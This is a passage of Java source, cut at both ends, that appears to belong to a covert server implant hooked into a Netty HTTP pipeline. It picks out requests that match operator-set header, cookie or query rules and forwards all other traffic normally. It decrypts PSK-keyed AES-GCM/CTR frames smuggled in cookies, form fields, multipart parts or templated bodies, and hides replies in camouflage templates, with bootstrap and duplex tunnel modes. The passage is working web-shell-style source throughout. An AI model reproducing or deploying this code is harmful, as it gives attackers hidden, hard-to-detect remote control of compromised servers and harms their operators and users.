    private static byte[] defaultSiteBaseId(byte[] psk) {
        try {
            return Arrays.copyOf(MessageDigest.getInstance("SHA-256").digest(concat(ascii("NNEP2-EP"), psk)), 12);
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] bootstrapDecodeHex(String value, int length) {
        if (value == null || value.length() != length * 2) return null;
        byte[] decoded = new byte[length];
        for (int index = 0; index < length; index++) {
            int high = Character.digit(value.charAt(index * 2), 16);
            int low = Character.digit(value.charAt(index * 2 + 1), 16);
            if (high < 0 || low < 0) return null;
            decoded[index] = (byte) ((high << 4) | low);
        }
        return decoded;
    }

    private static byte[] hmac(byte[] key, byte[] value, int offset, int length) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            mac.update(value, offset, length);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] hmacParts(byte[] key, byte[] first, byte[] second) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            if (first != null) mac.update(first);
            if (second != null) mac.update(second);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static void writeBigEndianInt(byte[] out, int offset, int value) {
        out[offset] = (byte) (value >>> 24);
        out[offset + 1] = (byte) (value >>> 16);
        out[offset + 2] = (byte) (value >>> 8);
        out[offset + 3] = (byte) value;
    }

    private static long readUnsignedInt(byte[] value, int offset) {
        return ((value[offset] & 255L) << 24) | ((value[offset + 1] & 255L) << 16)
                | ((value[offset + 2] & 255L) << 8) | (value[offset + 3] & 255L);
    }

    private static byte[] statelessAad(int direction, int suite, int innerLength, byte[] outerNonce) {
        byte[] aad = new byte[19];
        aad[0] = 0x50;
        aad[1] = (byte) direction;
        aad[2] = (byte) suite;
        writeBigEndianInt(aad, 3, innerLength);
        System.arraycopy(outerNonce, 0, aad, 7, 12);
        return aad;
    }

    private static byte[] aesGcm(byte[] key, byte[] nonce, byte[] aad, byte[] source,
                                 int offset, int length, boolean encrypt) throws Exception {
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(encrypt ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(Arrays.copyOf(key, 16), "AES"), new GCMParameterSpec(128, nonce));
        cipher.updateAAD(aad);
        return cipher.doFinal(source, offset, length);
    }

    private static byte[] aesCtr(byte[] key, byte[] nonce, byte[] source,
                                 int offset, int length, boolean encrypt) throws Exception {
        byte[] iv = new byte[16];
        System.arraycopy(nonce, 0, iv, 0, 12);
        iv[15] = 1;
        Cipher cipher = Cipher.getInstance("AES/CTR/NoPadding");
        cipher.init(encrypt ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(Arrays.copyOf(key, 16), "AES"), new IvParameterSpec(iv));
        return cipher.doFinal(source, offset, length);
    }

    private static byte[] sealStateless(int suite, byte[][] keys, byte[] inner, byte[] outerNonce) {
        try {
            byte[] aad = statelessAad(1, suite, inner.length, outerNonce);
            byte[] result = new byte[12 + inner.length + 16];
            System.arraycopy(outerNonce, 0, result, 0, 12);
            if (suite == 1) {
                byte[] ctAndTag = aesGcm(keys[3], outerNonce, aad, inner, 0, inner.length, true);
                System.arraycopy(ctAndTag, 0, result, 12, ctAndTag.length);
            } else {
                byte[] ct = aesCtr(keys[3], outerNonce, inner, 0, inner.length, true);
                System.arraycopy(ct, 0, result, 12, ct.length);
                byte[] tag = hmacParts(keys[4], aad, ct);
                System.arraycopy(tag, 0, result, 12 + ct.length, 16);
            }
            return result;
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static Object[] unpackStateless(byte[] wire, boolean expectResp, byte[][] keys,
                                            byte[] siteBaseId, boolean checkReplay) {
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE || wire.length > NN_MAX_FRAME_SIZE) return null;
        byte[] outerNonce = Arrays.copyOfRange(wire, 0, 12);
        byte[] ct = Arrays.copyOfRange(wire, 12, wire.length - 16);
        byte[] tag = Arrays.copyOfRange(wire, wire.length - 16, wire.length);
        byte[] encKey = expectResp ? keys[3] : keys[1];
        byte[] macKey = expectResp ? keys[4] : keys[2];
        int direction = expectResp ? 1 : 0;
        byte[] inner = null;
        int matchedSuite = 0;
        for (int suite = 1; suite <= 2; suite++) {
            byte[] aad = statelessAad(direction, suite, ct.length, outerNonce);
            if (suite == 1) {
                try {
                    inner = aesGcm(encKey, outerNonce, aad, wire, 12, ct.length + 16, false);
                    matchedSuite = 1;
                    break;
                } catch (Throwable ignored) {
                }
            } else {
                byte[] expectedTag = Arrays.copyOf(hmacParts(macKey, aad, ct), 16);
                if (!MessageDigest.isEqual(expectedTag, tag)) continue;
                try {
                    inner = aesCtr(encKey, outerNonce, wire, 12, ct.length, false);
                    matchedSuite = 2;
                    break;
                } catch (Throwable ignored) {
                }
            }
        }
        if (inner == null || inner.length < FRAME_HEADER_BYTES) return null;
        if (inner[0] != keys[0][0] || inner[1] != keys[0][1]) return null;
        int version = (inner[2] & 255) >>> 4;
        int mode = inner[2] & 15;
        int flags = inner[3] & 255;
        int suite = inner[4] & 255;
        if (version != 5 || mode > 8 || suite != matchedSuite) return null;
        if (((flags & 1) != 0) != expectResp) return null;
        int payloadLength = ((inner[5] & 255) << 16) | ((inner[6] & 255) << 8) | (inner[7] & 255);
        if (payloadLength < 0 || payloadLength > 1048576 || payloadLength != inner.length - FRAME_HEADER_BYTES) {
            return null;
        }
        for (int index = 0; index < 12; index++) {
            if (inner[index + 8] != siteBaseId[index]) return null;
        }
        byte[] nonce = Arrays.copyOfRange(inner, 24, 36);
        if (!expectResp) {
            long currentSeconds = System.currentTimeMillis() / 1000L;
            long requestSeconds = readUnsignedInt(inner, 24);
            if (Math.abs(currentSeconds - requestSeconds) > 120L) return null;
            if (checkReplay) {
                synchronized (REPLAY_NONCES) {
                    for (byte[] previous : REPLAY_NONCES) {
                        if (previous != null && Arrays.equals(nonce, previous)) return null;
                    }
                    REPLAY_NONCES[replayCursor] = nonce;
                    replayCursor = (replayCursor + 1) & 255;
                }
            }
        }
        return new Object[]{Integer.valueOf(mode), Integer.valueOf(flags), Arrays.copyOfRange(inner, 36, 48),
                nonce, Arrays.copyOfRange(inner, FRAME_HEADER_BYTES, inner.length),
                Arrays.copyOfRange(inner, 20, 24), Integer.valueOf(suite),
                Arrays.copyOf(inner, FRAME_HEADER_BYTES)};
    }

    private static byte[] ascii(String value) {
        return value.getBytes(java.nio.charset.Charset.forName("UTF-8"));
    }

    private static byte[] concat(byte[]... values) {
        int length = 0;
        for (byte[] value : values) length += value.length;
        byte[] output = new byte[length];
        int offset = 0;
        for (byte[] value : values) {
            System.arraycopy(value, 0, output, offset, value.length);
            offset += value.length;
        }
        return output;
    }

    private static int b64Val(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+' || c == '-') return 62;
        if (c == '/' || c == '_') return 63;
        return -1;
    }

    protected static byte[] decodeBase64(String s) {
        if (s == null || s.length() == 0) {
            return new byte[0];
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream((s.length() * 3) / 4);
        int buf = 0;
        int bits = 0;
        int len = s.length();
        for (int i = 0; i < len; i++) {
            char c = s.charAt(i);
            if (c == '=') {
                break;
            }
            int v = b64Val(c);
            if (v < 0) {
                continue;
            }
            buf = (buf << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 0xFF);
            }
        }
        return out.toByteArray();
    }
    protected static byte[] decodeBase64Url(String s) {
        if (s == null || s.length() == 0) return new byte[0];
        int padding = 0;
        int firstPadding = s.indexOf('=');
        if (firstPadding >= 0) {
            padding = s.length() - firstPadding;
            if (padding > 2) return null;
            for (int i = firstPadding; i < s.length(); i++) if (s.charAt(i) != '=') return null;
            if ((s.length() % 4) != 0) return null;
        } else if ((s.length() % 4) == 1) {
            return null;
        }
        StringBuilder normalized = new StringBuilder(s);
        while ((normalized.length() % 4) != 0) normalized.append('=');
        ByteArrayOutputStream out = new ByteArrayOutputStream((normalized.length() * 3) / 4);
        int buf = 0;
        int bits = 0;
        for (int i = 0; i < normalized.length(); i++) {
            char c = normalized.charAt(i);
            if (c == '=') break;
            int v;
            if (c >= 'A' && c <= 'Z') v = c - 'A';
            else if (c >= 'a' && c <= 'z') v = c - 'a' + 26;
            else if (c >= '0' && c <= '9') v = c - '0' + 52;
            else if (c == '-') v = 62;
            else if (c == '_') v = 63;
            else return null;
            buf = (buf << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 0xFF);
            }
        }
        return out.toByteArray();
    }
    protected static String encodeBase64Url(byte[] value) {
        if (value == null || value.length == 0) {
            return "";
        }
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int index = 0;
        while (index + 2 < value.length) {
            int a = value[index++] & 255;
            int b = value[index++] & 255;
            int c = value[index++] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[((a & 3) << 4) | (b >>> 4)]);
            out.append(alphabet[((b & 15) << 2) | (c >>> 6)]);
            out.append(alphabet[c & 63]);
        }
        int remaining = value.length - index;
        if (remaining == 1) {
            int a = value[index] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[(a & 3) << 4]);
        } else if (remaining == 2) {
            int a = value[index++] & 255;
            int b = value[index] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[((a & 3) << 4) | (b >>> 4)]);
            out.append(alphabet[(b & 15) << 2]);
        }
        return out.toString();
    }
    protected Object getConnector() throws Exception {
        Object current = sharedConnector;
        if (current == null) return connector;
        connector = current;
        return current;
    }
    private static String mediaType(String value) {
        int semi = value.indexOf(';');
        return (semi < 0 ? value : value.substring(0, semi)).trim();
    }
    protected static boolean matchValue(String actual, String op, String expected) {
        if ("exists".equals(op)) return actual != null && actual.length() > 0;
        if (actual == null) return false;
        if ("exact".equals(op)) return actual.equals(expected);
        if ("prefix".equals(op)) return expected.length() == 0 || actual.startsWith(expected);
        if ("contains".equals(op)) return expected.length() == 0 || actual.indexOf(expected) >= 0;
        return false;
    }
    protected static byte[] decodeConfiguredPayloadRaw(byte[] value) {
        return value;
    }
    protected static byte[] decodeConfiguredPayloadBase64(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }
    protected static byte[] decodeConfiguredPayloadBase64Url(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64Url(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }
    protected static byte[] decodeConfiguredPayloadHex(byte[] value) {
        if (value == null) return null;
        String text;
        try { text = new String(value, "UTF-8"); } catch (Exception ignored) { return null; }
        if ((text.length() & 1) != 0) return null;
        ByteArrayOutputStream out = new ByteArrayOutputStream(text.length() / 2);
        for (int i = 0; i < text.length(); i += 2) {
            int hi = Character.digit(text.charAt(i), 16);
            int lo = Character.digit(text.charAt(i + 1), 16);
            if (hi < 0 || lo < 0) return null;
            out.write((hi << 4) | lo);
        }
        return out.toByteArray();
    }
    private static String urlDecode(String value) {
        try { return URLDecoder.decode(value, "UTF-8"); } catch (Exception e) { return value; }
    }
    protected static byte[] extractAnchored(byte[] raw, String left, String right) {
        if (raw == null) return null;
        byte[] leftBytes;
        byte[] rightBytes;
        try {
            leftBytes = left == null ? new byte[0] : left.getBytes("UTF-8");
            rightBytes = right == null ? new byte[0] : right.getBytes("UTF-8");
        } catch (Exception e) {
            return null;
        }
        int start = leftBytes.length == 0 ? 0 : indexOf(raw, leftBytes, 0);
        if (start < 0) return null;
        if (leftBytes.length > 0) start += leftBytes.length;
        int end = rightBytes.length == 0 ? raw.length : indexOf(raw, rightBytes, start);
        if (end < 0 || end < start) return null;
        byte[] out = new byte[end - start];
        System.arraycopy(raw, start, out, 0, out.length);
        return out;
    }
    protected static String queryValue(String query, String name) {
        if (query == null || name == null) return null;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8"))) return URLDecoder.decode(value, "UTF-8");
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return null;
    }
    private static String cookieValue(String header, String name) {
        if (header == null || name == null) return null;
        String[] parts = header.split(";");
        for (int i = 0; i < parts.length; i++) {
            String part = parts[i].trim();
            int eq = part.indexOf('=');
            if (eq > 0 && name.equals(part.substring(0, eq).trim())) return part.substring(eq + 1).trim();
        }
        return null;
    }
    private static boolean matchQuery(String query, String name, String op, String expected) {
        if (query == null || name == null) return false;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8")) && matchValue(URLDecoder.decode(value, "UTF-8"), op, expected)) return true;
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return false;
    }
    protected static byte[] extractRawMultipartPart(byte[] raw, String fieldName, String contentType) {
        if (raw == null || contentType == null) return null;
        String lower = contentType.toLowerCase(Locale.ENGLISH);
        int boundaryIndex = lower.indexOf("boundary=");
        if (boundaryIndex < 0) return null;
        String boundary = contentType.substring(boundaryIndex + 9).trim();
        int semi = boundary.indexOf(';');
        if (semi >= 0) boundary = boundary.substring(0, semi).trim();
        if (boundary.length() >= 2 && boundary.charAt(0) == '"' && boundary.charAt(boundary.length() - 1) == '"') {
            boundary = boundary.substring(1, boundary.length() - 1);
        }
        byte[] marker;
        try { marker = ("--" + boundary).getBytes("ISO-8859-1"); } catch (Exception e) { return null; }
        int cursor = 0;
        while (true) {
            int markerPos = indexOf(raw, marker, cursor);
            if (markerPos < 0) return null;
            int partStart = markerPos + marker.length;
            if (partStart + 1 < raw.length && raw[partStart] == '-' && raw[partStart + 1] == '-') return null;
            if (partStart + 1 < raw.length && raw[partStart] == '\r' && raw[partStart + 1] == '\n') partStart += 2;
            int headerEnd = indexOf(raw, new byte[]{'\r','\n','\r','\n'}, partStart);
            if (headerEnd < 0) return null;
            String headers;
            try { headers = new String(raw, partStart, headerEnd - partStart, "ISO-8859-1"); } catch (Exception e) { return null; }
            String disposition = null;
            String[] lines = headers.split("\\r\\n");
            for (int i = 0; i < lines.length; i++) if (lines[i].toLowerCase(Locale.ENGLISH).startsWith("content-disposition:")) disposition = lines[i];
            String quoted = "name=\"" + fieldName + "\"";
            String unquoted = "name=" + fieldName;
            if (disposition != null && (disposition.toLowerCase(Locale.ENGLISH).indexOf(quoted.toLowerCase(Locale.ENGLISH)) >= 0 || disposition.toLowerCase(Locale.ENGLISH).indexOf(unquoted.toLowerCase(Locale.ENGLISH)) >= 0)) {
                int bodyStart = headerEnd + 4;
                int next = indexOf(raw, marker, bodyStart);
                if (next < 0) return null;
                int bodyEnd = next;
                if (bodyEnd >= 2 && raw[bodyEnd - 2] == '\r' && raw[bodyEnd - 1] == '\n') bodyEnd -= 2;
                byte[] part = new byte[bodyEnd - bodyStart];
                System.arraycopy(raw, bodyStart, part, 0, part.length);
                return part;
            }
            cursor = headerEnd + 4;
        }
    }
    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        if (needle == null || needle.length == 0) return from;
        for (int i = from; i + needle.length <= haystack.length; i++) {
            int j = 0;
            while (j < needle.length && haystack[i + j] == needle[j]) j++;
            if (j == needle.length) return i;
        }
        return -1;
    }
    private static byte[] readStreamCapped(InputStream in, int initCap) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(initCap);
        byte[] buf = new byte[8192];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > cfgMaxEncodedBodyBytes()) {
                return null;
            }
            out.write(buf, 0, n);
        }
        if (total < NN_MIN_DUPLEX_SIZE) {
            return null;
        }
        return out.toByteArray();
    }
    private static byte[] decodeConfiguredPayload(byte[] value) {
        return decodeConfiguredPayloadRaw(value);
    }
    private static byte[] encodeConfiguredPayload(byte[] value, String encoding) {
        return encodeConfiguredPayloadRaw(value, encoding);
    }
    protected static byte[] encodeConfiguredPayloadRaw(byte[] value, String ignored) {
        return value == null ? new byte[0] : value;
    }
    protected static byte[] encodeConfiguredPayloadBase64(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadBase64Url(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64Url(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadHex(byte[] value, String ignored) {
        if (value == null) return new byte[0];
        byte[] out = new byte[value.length * 2];
        for (int i = 0; i < value.length; i++) {
            out[i * 2] = (byte) Character.forDigit((value[i] >>> 4) & 15, 16);
            out[i * 2 + 1] = (byte) Character.forDigit(value[i] & 15, 16);
        }
        return out;
    }
    protected static byte[] utf8Bytes(String value) {
        if (value == null) return null;
        try { return value.getBytes("UTF-8"); } catch (Exception e) { return new byte[0]; }
    }
    private static String encodeBase64(byte[] value) {
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) { int a = value[i++] & 255, b = value[i++] & 255, c = value[i++] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[((b & 15) << 2) | (c >>> 6)]).append(alphabet[c & 63]); }
        int rem = value.length - i;
        if (rem == 1) { int a = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[(a & 3) << 4]).append("=="); }
        else if (rem == 2) { int a = value[i++] & 255, b = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[(b & 15) << 2]).append('='); }
        return out.toString();
    }
    protected boolean matchNettyRule(HttpRequest request, String location, String name, String op, String expected) {
        if ("content_type".equals(location) && isNettyStreamRequest(request)) return true;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        String actual = "header".equals(location) ? request.headers().get(name)
                : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                : "content_type".equals(location) ? contentType : null;
        return matchValue(actual, op, expected);
    }
    private static byte[] extractFormField(byte[] raw, String fieldName) {
        if (raw == null) return null;
        String text;
        try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
        String value = queryValue(text, fieldName);
        return value == null ? null : utf8Bytes(value);
    }
    protected void handleNnepNetty(final ChannelHandlerContext ctx, final HttpRequest request, final byte[] body) {
        if (!matchesNettyRequest(request)) {
            ctx.fireChannelRead(request);
            if (body != null) ctx.fireChannelRead(Unpooled.wrappedBuffer(body));
            return;
        }
        if (isNettyStreamRequest(request)) {
            callStreamBridge(new Object[]{"handle_http", ctx, request, body});
            return;
        }
        io.netty.util.ReferenceCountUtil.retain(request);
        Thread worker = new Thread(() -> {
            try {
                handleNnepNettyAsync(ctx, request, body);
            } finally {
                io.netty.util.ReferenceCountUtil.release(request);
            }
        });
        worker.setDaemon(true);
        worker.setContextClassLoader(getClass().getClassLoader());
        worker.start();
    }

    protected boolean callStreamBridge(Object[] command) {
        Object bridge = streamBridge;
        return bridge != null && bridge.equals(command);
    }

    protected boolean isNettyStreamRequest(HttpRequest request) {
        return callStreamBridge(new Object[]{"is_stream", request});
    }

    private void handleNnepNettyAsync(final ChannelHandlerContext ctx, final HttpRequest request, final byte[] body) {
        byte[] wire = body == null ? null : decodeNettyBody(request, body);
        byte[] responseBody = null;
        int status = 400;
        try {
            if (wire != null && wire.length >= NN_MIN_DUPLEX_SIZE && wire.length <= NN_MAX_FRAME_SIZE) {
                byte[][] holder = new byte[1][];
                status = 403;
                int flags = peekFrameFlags(wire);
                boolean bootstrap = flags >= 0 && (flags & FLAG_BOOTSTRAP) != 0;
                boolean duplex = flags >= 0 && (flags & FLAG_DUPLEX) != 0;
                if (bootstrap) {
                    holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                } else if (duplex) {
                    Object current = null;
                    try { current = getConnector(); } catch (Exception ignored) { }
                    if (current != null) {
                        boolean bridgeHandled = callStreamBridge(new Object[]{"handle_duplex", wire,
                                ctx, request, duplexFormat(), holder});
                        if (bridgeHandled && holder[0] == null) return;
                    }
                } else {
                    boolean bridgeHandled = flags < 0 && callStreamBridge(new Object[]{"handle_duplex", wire,
                            ctx, request, duplexFormat(), holder});
                    if (bridgeHandled) {
                        if (holder[0] == null) return;
                    } else if (wire.length < NN_MIN_FRAME_SIZE) {
                        status = 400;
                    } else {
                        Object current = getConnector();
                        if (current != null) {
                            boolean accepted = current.equals(new Object[]{"frame", wire, holder,
                                    Integer.valueOf((int) (System.currentTimeMillis() / 1000L))});
                            if (!accepted || holder[0] == null) {
                                holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                            }
                        } else {
                            holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                        }
                    }
                }
                if (holder[0] != null) {
                    responseBody = encodeNettyResponse(holder[0], request);
                    status = cfgRespStatus();
                }
            }
        } catch (Throwable error) {
            status = 500;
        }
        final byte[] output = responseBody;
        final int responseStatus = status;
        ctx.executor().execute(() -> writeNettyResponse(ctx, request, responseStatus, output));
    }

    private byte[] encodeNettyResponse(byte[] wire, HttpRequest request) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        String carrier = cfgRespCarrierType();
        if ("template".equalsIgnoreCase(carrier)) {
            byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
            byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
            byte[] body = new byte[prefix.length + encoded.length + suffix.length];
            System.arraycopy(prefix, 0, body, 0, prefix.length);
            System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
            System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
            return body;
        }
        return encoded;
    }
    protected boolean matchesNettyRequest(HttpRequest request) {
        if (request == null) return false;
        if (cfgRequestMethod().length() > 0 && !cfgRequestMethod().equalsIgnoreCase(request.method().name())) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        if (cfgRequestContentType().length() > 0 && (contentType == null || !mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType())))) return false;
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            String location = rules[i] == null ? "" : rules[i].toLowerCase();
            String name = rules[i + 1] == null ? "" : rules[i + 1];
            String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
            String expected = rules[i + 3] == null ? "" : rules[i + 3];
            String actual = "header".equals(location) ? request.headers().get(name)
                    : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                    : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                    : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                    : "content_type".equals(location) ? contentType : null;
            if (!matchValue(actual, op, expected)) return false;
        }
        if (rules != null && rules.length > 0) return true;
        if ("none".equalsIgnoreCase(cfgTrafficMode())) return true;
        if ("req_param".equalsIgnoreCase(cfgTrafficMode())) return matchQuery(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", cfgTrafficName(), "exact", cfgTrafficValue());
        String value = request.headers().get(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesNettyRequestNone(HttpRequest request) {
        return request != null && matchesNettyRequestShape(request);
    }
    protected boolean matchesNettyRequestHeader(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String value = request.headers().get(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesNettyRequestQuery(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String query = request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "";
        return matchQuery(query, cfgTrafficName(), "exact", cfgTrafficValue());
    }
    protected boolean matchesNettyRequestRules(HttpRequest request) {
        if (request == null || !matchesNettyRequestShape(request)) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            String location = rules[i] == null ? "" : rules[i].toLowerCase();
            String name = rules[i + 1] == null ? "" : rules[i + 1];
            String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
            String expected = rules[i + 3] == null ? "" : rules[i + 3];
            String actual = "header".equals(location) ? request.headers().get(name)
                    : "query".equals(location) ? queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", name)
                    : "cookie".equals(location) ? cookieValue(request.headers().get(HttpHeaderNames.COOKIE), name)
                    : "path".equals(location) ? request.uri().split("\\?", 2)[0]
                    : "content_type".equals(location) ? contentType : null;
            if ("content_type".equals(location) && isNettyStreamRequest(request)) continue;
            if (!matchValue(actual, op, expected)) return false;
        }
        return true;
    }
    private boolean matchesNettyRequestShape(HttpRequest request) {
        if (isNettyStreamRequest(request)) return true;
        if (cfgRequestMethod().length() > 0 && !cfgRequestMethod().equalsIgnoreCase(request.method().name())) return false;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        return cfgRequestContentType().length() == 0 || (contentType != null
                && mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType())));
    }
    protected boolean matchesNettyRequestShapeAny(HttpRequest request) {
        return request != null;
    }
    protected boolean matchesNettyRequestShapeMethod(HttpRequest request) {
        return request != null && (isNettyStreamRequest(request)
                || cfgRequestMethod().equalsIgnoreCase(request.method().name()));
    }
    protected boolean matchesNettyRequestShapeContent(HttpRequest request) {
        if (request == null) return false;
        if (isNettyStreamRequest(request)) return true;
        String contentType = request.headers().get(HttpHeaderNames.CONTENT_TYPE);
        return contentType != null && mediaType(contentType).equalsIgnoreCase(mediaType(cfgRequestContentType()));
    }
    protected boolean matchesNettyRequestShapeMethodContent(HttpRequest request) {
        return matchesNettyRequestShapeMethod(request) && matchesNettyRequestShapeContent(request);
    }
    protected byte[] decodeNettyBody(HttpRequest request, byte[] body) {
        String carrier = cfgRequestCarrierType();
        if ("template".equalsIgnoreCase(carrier)) body = extractAnchored(body, cfgReqLeftAnchor(), cfgReqRightAnchor());
        if ("form_field".equalsIgnoreCase(carrier)) body = extractFormField(body, cfgRequestFieldName());
        if ("multipart_field".equalsIgnoreCase(carrier)) body = extractRawMultipartPart(body, cfgRequestFieldName(), request.headers().get(HttpHeaderNames.CONTENT_TYPE));
        if ("header".equalsIgnoreCase(carrier)) body = utf8Bytes(request.headers().get(cfgRequestFieldName()));
        if ("query".equalsIgnoreCase(carrier)) body = utf8Bytes(queryValue(request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "", cfgRequestFieldName()));
        if ("cookie".equalsIgnoreCase(carrier)) body = utf8Bytes(request.headers().get(HttpHeaderNames.COOKIE));
        return decodeConfiguredPayload(body);
    }
    protected byte[] decodeNettyBodyRaw(HttpRequest request, byte[] body) {
        return body;
    }
    protected byte[] decodeNettyBodyTemplate(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractAnchored(body, cfgReqLeftAnchor(), cfgReqRightAnchor()));
    }
    protected byte[] decodeNettyBodyFormField(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractFormField(body, cfgRequestFieldName()));
    }
    protected byte[] decodeNettyBodyMultipartField(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(extractRawMultipartPart(body, cfgRequestFieldName(), request.headers().get(HttpHeaderNames.CONTENT_TYPE)));
    }
    protected byte[] decodeNettyBodyHeader(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(utf8Bytes(request.headers().get(cfgRequestFieldName())));
    }
    protected byte[] decodeNettyBodyQuery(HttpRequest request, byte[] body) {
        String query = request.uri().contains("?") ? request.uri().substring(request.uri().indexOf('?') + 1) : "";
        return decodeConfiguredPayload(utf8Bytes(queryValue(query, cfgRequestFieldName())));
    }
    protected byte[] decodeNettyBodyCookie(HttpRequest request, byte[] body) {
        return decodeConfiguredPayload(utf8Bytes(cookieValue(request.headers().get(HttpHeaderNames.COOKIE), cfgRequestFieldName())));
    }
    protected void writeNettyResponse(ChannelHandlerContext ctx, HttpRequest request, int status, byte[] body) {
        byte[] value = body == null ? new byte[0] : body;
        String responseCarrier = cfgRespCarrierType();
        String responseHeaderValue = null;
